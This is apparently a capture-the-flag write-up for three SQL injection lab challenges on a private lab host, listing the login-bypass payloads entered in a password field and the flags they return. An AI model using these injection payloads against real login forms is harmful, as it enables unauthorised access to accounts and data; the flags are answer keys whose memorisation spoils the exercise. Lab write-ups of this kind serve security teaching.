## 10.1
```bash
#Open http://192.168.100.10/sql1/
#Enter the following payload in the Password field and submit:
' or 1=1-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{oryes_a0e49ae}`

## 10.2
```bash
#Open http://192.168.100.10/sql2/
#Enter the following payload in the Password field and submit:
') or username='admin'-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{simpleSQLi_182bb10}`

## 10.3
```bash
#Open http://192.168.100.10/sql3/
#Enter the following payload in the Password field and submit:
') union select 'admin'-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{unionDATA_70fc57e}`
